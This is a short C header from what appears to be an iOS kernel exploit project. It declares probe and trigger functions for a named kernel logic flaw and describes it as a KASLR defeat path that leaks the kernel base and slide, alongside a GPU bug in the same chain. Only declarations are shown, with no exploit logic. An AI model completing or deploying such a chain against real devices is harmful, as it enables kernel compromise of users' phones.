// kernel_layout.h — CVE-2026-132416: Kernel logic error → memory layout leak
// "An app may be able to determine kernel memory layout" — provides
// an alternative KASLR defeat path alongside GPU F1OOB.
// Fixed in iOS 27.1, live on beta 3.

#ifndef KERNEL_LAYOUT_H
#define KERNEL_LAYOUT_H

#include <stdint.h>
#include <stdbool.h>

typedef struct {
    bool probe_ok;           // kernel interface reachable
    bool layout_leaked;      // kernel memory layout obtained
    uint64_t kernel_base;    // leaked kernel base address
    uint64_t kaslr_slide;    // computed KASLR slide
    char detail[256];
} kernel_layout_result_t;

/// Probe whether the kernel layout leak is reachable.
kernel_layout_result_t kernel_layout_probe(void);

/// Trigger the layout leak to determine kernel base and KASLR slide.
kernel_layout_result_t kernel_layout_trigger(void);

/// Get the leaked kernel base (0 if not yet leaked).
uint64_t kernel_layout_get_base(void);

/// Get the KASLR slide (0 if not yet computed).
uint64_t kernel_layout_get_slide(void);

#endif
